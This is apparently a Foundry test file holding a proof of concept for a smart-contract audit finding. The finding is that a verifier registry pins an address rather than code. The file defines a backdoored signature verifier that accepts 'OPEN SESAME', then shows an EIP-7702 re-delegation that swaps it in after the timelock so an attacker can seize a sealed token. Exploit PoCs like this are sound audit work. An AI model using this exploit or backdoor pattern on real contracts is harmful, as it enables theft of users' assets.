// SPDX-License-Identifier: MIT
pragma solidity 0.8.36;

import {Base} from "../Base.t.sol";
import {Seal} from "../../src/seal/Seal.sol";
import {VerifierRegistry} from "../../src/seal/VerifierRegistry.sol";
import {IPQVerifier} from "../../src/interfaces/IPQVerifier.sol";
import {MockPQVerifier} from "../mocks/MockPQVerifier.sol";

/// Behaves like the honest verifier, except that it also accepts the magic signature "OPEN SESAME".
/// The KAT cannot tell (the valid answer passes, both mutants fail).
contract BackdoorVerifier is IPQVerifier {
    MockPQVerifier public immutable honest;

    constructor(MockPQVerifier honest_) {
        honest = honest_;
    }

    function verify(bytes calldata publicKey, bytes calldata message, bytes calldata signature)
        external
        view
        returns (bool)
    {
        if (keccak256(signature) == keccak256("OPEN SESAME")) return true;
        return honest.verify(publicKey, message, signature);
    }
}

/// PoC for "verifier-code-not-pinned": the registry pins an address, not code. An EIP-7702
/// delegated EOA passes the KAT and the 30-day timelock while pointing at honest code, then one
/// ECDSA-signed re-delegation swaps in a backdoor with no timelock and no registry event.
contract VerifierCodeNotPinnedPoC is Base {
    Seal council;
    bytes councilPk = bytes("council falcon");

    address e; // the EOA that will be the "verifier"
    uint256 eKey; // its secp256k1 key: the real master key once it is the verifier

    address attacker = makeAddr("attacker");

    function setUp() public override {
        super.setUp();
        council = _sealFor(councilPk, bytes("council backup"));
        registry.setGovernor(address(council));
        (e, eKey) = makeAddrAndKey("7702 verifier eoa");
    }

    function _delegate(address impl) internal {
        vm.signAndAttachDelegation(impl, eKey);
        // Any call carries the type-4 authorization; this one is a harmless view call.
        IPQVerifier(e).verify("", "", "");
    }

    function _sealedBoyForAlice() internal returns (Seal aliceSeal, uint256 id) {
        aliceSeal = _aliceSeal();
        _mint(alice, 1);
        id = boys.totalMinted(); // first minted id
        vm.prank(alice);
        boys.transferFrom(alice, address(aliceSeal), id);
        assertTrue(boys.isSealed(id));
    }

    function test_7702Verifier_swapsCodeAfterTimelock() public {
        (Seal aliceSeal, uint256 id) = _sealedBoyForAlice();

        // 1) E delegates (7702) to the genuine, honest verifier code.
        _delegate(address(falcon));
        assertEq(e.code.length, 23);
        assertEq(bytes3(e.code), bytes3(0xef0100));

        // 2) Governor proposes E. The KAT passes. 30 days pass. activate() re-runs the KAT: passes.
        _exec(council, councilPk, _call(address(registry), 0, abi.encodeCall(VerifierRegistry.propose, (FALCON, e, _emptyKat()))), 0);
        (address next,) = registry.pending(FALCON);
        assertEq(next, e);
        vm.warp(vm.getBlockTimestamp() + registry.TIMELOCK());
        registry.activate(FALCON);
        assertEq(registry.verifierOf(FALCON), e);

        // E behaves honestly: a junk signature is refused through the Seal.
        Seal.Call[] memory steal = _call(address(boys), 0, abi.encodeCall(boys.transferFrom, (address(aliceSeal), attacker, id)));
        uint256 deadline = vm.getBlockTimestamp() + 1 hours;
        vm.prank(attacker);
        vm.expectRevert(Seal.BadSignature.selector);
        aliceSeal.execute(steal, deadline, 0, alicePk, bytes("OPEN SESAME"));

        // and a real owner action still works.
        _exec(aliceSeal, alicePk, _call(address(boys), 0, abi.encodeCall(boys.ownerOf, (id))), 0);

        // 3) One ECDSA-signed type-4 authorization re-delegates E to a backdoor. No timelock,
        //    no proposal, no registry event.
        BackdoorVerifier backdoor = new BackdoorVerifier(falcon);
        _delegate(address(backdoor));
        assertEq(registry.verifierOf(FALCON), e); // registry is unchanged
        (next,) = registry.pending(FALCON);
        assertEq(next, address(0)); // nothing was ever pending

        // The backdoored verifier still passes the stored KAT, so even a re-check would not notice.
        // 4) The attacker moves Alice's sealed Boy with no post-quantum signature at all.
        vm.prank(attacker);
        aliceSeal.execute(steal, deadline, 0, alicePk, bytes("OPEN SESAME"));
        assertEq(boys.ownerOf(id), attacker);
        assertFalse(boys.isSealed(id));
    }

    function test_7702Verifier_acceptedByConstructor_thenSwapped() public {
        _delegate(address(falcon));

        uint8[] memory algs = new uint8[](1);
        algs[0] = FALCON;
        address[] memory vs = new address[](1);
        vs[0] = e;
        VerifierRegistry.KnownAnswer[] memory kats = new VerifierRegistry.KnownAnswer[](1);
        kats[0] = _kat(falcon);
        VerifierRegistry r = new VerifierRegistry(algs, vs, kats); // accepted, no timelock
        assertEq(r.verifierOf(FALCON), e);
        assertFalse(r.verify(FALCON, bytes("pk"), bytes("msg"), bytes("OPEN SESAME")));

        _delegate(address(new BackdoorVerifier(falcon)));
        assertTrue(r.verify(FALCON, bytes("pk"), bytes("msg"), bytes("OPEN SESAME")));
    }

    function _emptyKat() internal pure returns (VerifierRegistry.KnownAnswer memory k) {}
}
